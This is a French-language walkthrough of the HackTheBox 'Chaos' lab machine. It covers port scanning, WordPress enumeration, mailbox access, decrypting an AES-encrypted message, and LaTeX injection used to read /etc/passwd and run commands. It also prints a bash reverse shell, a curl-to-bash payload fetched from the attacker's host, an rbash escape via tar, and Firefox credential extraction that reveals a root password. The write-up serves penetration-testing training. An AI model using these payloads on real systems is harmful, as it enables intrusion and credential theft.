---
description: >-
  Chaos HackTheBox Medium Linux machine writeup covering Password Guessing, abusing e-mail service (claws-mail), Crypto Challenge (Decrypt Secret Message - AES Encrypted), and LaTeX Injection (RCE), with practical commands, foothold analysis, and privilege escalation notes.
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Chaos HackTheBox Writeup
{% embed url="https://app.hackthebox.com/machines/Chaos" %}

{% hint style="warning" %}
**Skills:**

* Password Guessing
* Abusing e-mail service (claws-mail)
* Crypto Challenge (Decrypt Secret Message - AES Encrypted)
* LaTeX Injection (RCE)
* Bypassing rbash (Restricted Bash)
* Extracting Credentials from Firefox Profile
{% endhint %}

## Reconnaissance:

**Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap.

<figure><img src="../../../.gitbook/assets/image (2869).png" alt="" width="563"><figcaption></figcaption></figure>

**Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible.

<figure><img src="../../../.gitbook/assets/{70B3A7B9-6188-47CE-AC9D-BC44555F0424}.png" alt="" width="563"><figcaption></figcaption></figure>

**Recherche des ports ouverts avec Nmap :**

```bash
nmap -p- --open -sS -n -Pn --min-rate 5000 -vvvv 10.10.10.120 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/{8637BA8B-D422-426D-8830-47F8F9543716}.png" alt=""><figcaption></figcaption></figure>

**Analyse des ports ouverts avec extractPorts (**&#x38;0,110,143,993,995,10000)

Utilisation de la fonction extractPorts pour afficher de manière synthétique les ports ouverts et les copier dans le clipboard.

<figure><img src="../../../.gitbook/assets/{7CDE77E1-88EA-41E1-9182-814286D69E48}.png" alt="" width="563"><figcaption></figcaption></figure>

**Scan de la version des ports avec Nmap:**

Utilisation de Nmap pour scanner la version des ports et extraction des informations dans le fichier "targeted" :

```bash
nmap -sCV -p80,110,143,993,995,10000 10.10.10.120 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (2870).png" alt=""><figcaption></figcaption></figure>

## **Exploitation**

#### **Port 80 - Web Enumeration**

L'accès direct via l'IP est bloqué. Nous ajoutons donc le domaine `chaos.htb` dans `/etc/hosts`.

<figure><img src="../../../.gitbook/assets/{9500F56C-4582-490F-B51E-55D0E04DB221}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{4FE99E6E-196B-48D0-9891-E8FD9C403071}.png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{1596CF3F-80BE-4E63-9C8F-A27BB29D593A}.png" alt=""><figcaption></figcaption></figure>

#### **Fuzzing des Directoires**

```bash
gobuster dir -u http://chaos.htb/ -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 100 -r
```

Aucun résultat.

<figure><img src="../../../.gitbook/assets/{25D8CA6E-70CF-42FD-A2B7-9E0175D42B3B}.png" alt=""><figcaption></figcaption></figure>

**Fuzzing via l'adresse IP :**

```bash
gobuster dir -u http://10.10.10.120 -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 100 -r
```

Nous trouvons un dossier `/wp` indiquant WordPress.

<figure><img src="../../../.gitbook/assets/{03982E5B-29D5-4C96-8074-1A146502D79A}.png" alt=""><figcaption></figcaption></figure>

Ajout du sous-domaine `wordpress.chaos.htb` dans `/etc/hosts`.

<figure><img src="../../../.gitbook/assets/{3631936B-8AA1-4C66-A3DF-18719A78485F}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{05592AE1-1B88-4512-B12D-74F76D58C5EC}.png" alt="" width="563"><figcaption></figcaption></figure>

### **WordPress Enumeration**

<figure><img src="../../../.gitbook/assets/image (2871).png" alt=""><figcaption></figcaption></figure>

Nous trouvons un utilisateur `Human` sur WordPress.

<figure><img src="../../../.gitbook/assets/image (2872).png" alt=""><figcaption></figcaption></figure>

### **Password Guessing**

Un article WordPress contient un mot de passe. Nous testons `Human` et cela fonctionne.

<figure><img src="../../../.gitbook/assets/image (2873).png" alt=""><figcaption></figcaption></figure>

Nous trouvons des identifiants pour un webmail :

* **username**: ayush
* **password**: jiujitsu

## **Port 993/995 - Webmail**

Le port 993 indique un serveur de mail IMAP.

<figure><img src="../../../.gitbook/assets/image (2875).png" alt=""><figcaption></figcaption></figure>

Nous utilisons `claws-mail` pour accéder à la boîte mail d'Ayush.

```bash
claws-mail
```

<figure><img src="../../../.gitbook/assets/{C5AD9C13-EB8E-4368-A0A4-A0676498D4B9}.png" alt="" width="415"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{DC3C6847-4A58-47AF-B7DA-FE60510B40C5}.png" alt="" width="563"><figcaption></figcaption></figure>

Dans un mail, nous trouvons deux fichiers attachés et le message :

> Salut, Sahay
>
> Vérifie le fichier enmsg.txt. Tu es le mot de passe XD. J’ai aussi joint le script que j’ai utilisé pour chiffrer. Merci

<figure><img src="../../../.gitbook/assets/{D46A14D5-0124-453F-8B24-01F37B8171CE}.png" alt=""><figcaption></figcaption></figure>

## **Decrypt Secret Message - AES Encrypted**

<figure><img src="../../../.gitbook/assets/image (2876).png" alt=""><figcaption></figcaption></figure>

Nous avons identifié un script `decrypt.py` sur GitHub, qui appartient au même projet

<figure><img src="../../../.gitbook/assets/image (2877).png" alt=""><figcaption></figcaption></figure>

{% embed url="https://github.com/vj0shii/File-Encryption-Script/blob/master/decrypt.py" %}

#### On execute:

```bash
python3 decrypt.py
Enter filename: ./enim_msg.txt
Enter password: sahay
```

Le contenu est décodé avec `base64` :

<figure><img src="../../../.gitbook/assets/{2357600A-2C93-4BDB-B3EA-625F2DB12002}.png" alt=""><figcaption></figcaption></figure>

```bash
cat im_msg.txt | base64 -d; echo
```

Le message révèle un service LaTeX sur `http://chaos.htb/J00_w1ll_f1Nd_n07H1n9_H3r3`

> **Salut Sahay,**
>
> Veuillez découvrir notre nouveau service qui crée des PDF.
>
> P.S. – Comme tu me l'as conseillé, j'ai chiffré le message important. 😊
>
> [http://chaos.htb/J00\_w1ll\_f1Nd\_n07H1n9\_H3r3](http://chaos.htb/J00_w1ll_f1Nd_n07H1n9_H3r3)
>
> **Contrôles de blocage**
>
> Merci,\
> **Ayush**
>
> Thanks, Ayush

<figure><img src="../../../.gitbook/assets/{4F08ABD9-C9C6-40D2-885E-2FF781D45E61}.png" alt=""><figcaption></figcaption></figure>

## **LaTeX Injection Vulnerabilité**

### LaTeX Injection (file reader)

<figure><img src="../../../.gitbook/assets/{D11A817B-9E75-4F22-9048-F28ADB0BFF85}.png" alt=""><figcaption></figcaption></figure>

Nous interceptons la requête

<figure><img src="../../../.gitbook/assets/{B80F570A-F75F-4E0F-BACE-44ED121823D2}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{3F31B925-0999-4D13-89B1-689C3CC6E967}.png" alt=""><figcaption></figcaption></figure>

#### Document PDF LaTeX:

<figure><img src="../../../.gitbook/assets/{786F4FBA-A05A-448B-98E7-D809F646870F}.png" alt=""><figcaption></figcaption></figure>

Nous injectons :

```latex
\input{/etc/passwd}
\include{password}
```

<figure><img src="../../../.gitbook/assets/{7650F86A-4514-4582-B2BE-61E6B10C4C49}.png" alt=""><figcaption></figcaption></figure>

### **Exploitation RCE via LaTeX**

Nous exécutons une commande `id` via :

```latex
\immediate\write18{id > output}
\newread\file
\openin\file=output
\read\file to\line
\text{\line}
\closein\file
```

<figure><img src="../../../.gitbook/assets/{9AFA8CE4-D320-4F50-B4D1-22DC77AC3151}.png" alt=""><figcaption></figcaption></figure>

#### **Reverse Shell**

Nous écoutons sur le port 443 :

```bash
nc -nvlp 443
```

Nous créons un script bash `index.html` :

```bash
 #!/bin/bash
 bash -i >& /dev/tcp/10.10.14.61/443 0>&1
```

Nous lançons un serveur web :

```bash
python3 -m http.server 80
```

Injection du payload :

```latex
\immediate\write18{curl http://10.10.14.61 | bash > output}
\newread\file
\openin\file=output
\read\file to\line
\text{\line}
\closein\file
```

<figure><img src="../../../.gitbook/assets/{E55FC9DB-C9E4-4D6E-9449-1FB79DC8AB03}.png" alt=""><figcaption></figcaption></figure>

## **Privilege Escalation**

### **Pivoting User Ayush - Bypass rbash**

Nous nous connectons en tant qu’Ayush, mais nous sommes limités à une shell `rbash`.

<figure><img src="../../../.gitbook/assets/{E7269D07-4C20-424B-9EF7-9E712E9408C2}.png" alt=""><figcaption></figcaption></figure>

Liste des commandes disponibles :

```bash
compgen -c
```

Nous trouvons `tar` et contournons `rbash` avec :

<figure><img src="../../../.gitbook/assets/image (2878).png" alt="" width="279"><figcaption></figcaption></figure>

{% embed url="https://gtfobins.github.io/gtfobins/tar/#shell" %}

```bash
tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec/bin/bash
export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
```

<figure><img src="../../../.gitbook/assets/{BD5A2740-866A-49E0-82EF-6940008D6F95}.png" alt=""><figcaption></figcaption></figure>

### Flag user.txt :)

Nous obtenons l’accès à un shell complet et récupérons `user.txt`.

<figure><img src="../../../.gitbook/assets/{98F8D35D-EB11-44D9-9471-3B2812FC3AE2}.png" alt="" width="449"><figcaption></figcaption></figure>

## **Extraction des Credentials Firefox**

Dans le dossier `.mozilla` d’Ayush, nous trouvons `key4.db` et `logins.json`.

<figure><img src="../../../.gitbook/assets/{ABE56395-52E7-47A5-A158-2751DAA891DF}.png" alt=""><figcaption></figcaption></figure>

Nous les transférons vers notre machine :

<figure><img src="../../../.gitbook/assets/image (2879).png" alt=""><figcaption></figcaption></figure>

```bash
python3 -m http.server 8080
wget -r chaos.htb:8080
```

<figure><img src="../../../.gitbook/assets/{7F048C52-413C-411D-AA78-D13832493613}.png" alt=""><figcaption></figcaption></figure>

Déchiffrement des identifiants avec `firefox_decrypt.py` :

{% embed url="https://github.com/unode/firefox_decrypt" %}

```bash
python3 firefox_decrypt.py chaos.htb:8080
```

Nous entrons `jiujitsu` comme mot de passe principal et récupérons :

<figure><img src="../../../.gitbook/assets/{CC0C45D8-BED8-4DDE-A59A-21B9B6FD2174}.png" alt=""><figcaption></figcaption></figure>

> Mot de passe principal pour le profil chaos.htb:8080/bzo7sjt1.default
>
> Website: https://chaos.htb:10000
>
> Username: 'root' Password: 'Thiv8wrej\~

Connexion en tant que root :

<figure><img src="../../../.gitbook/assets/{3BD0E5C2-8D36-4A6D-AF06-97FAD812FE32}.png" alt=""><figcaption></figcaption></figure>

### Flag root.txt

<figure><img src="../../../.gitbook/assets/{CEA5FF13-54E3-498F-B626-BF62E54A32FC}.png" alt="" width="494"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (2880).png" alt="" width="343"><figcaption></figcaption></figure>
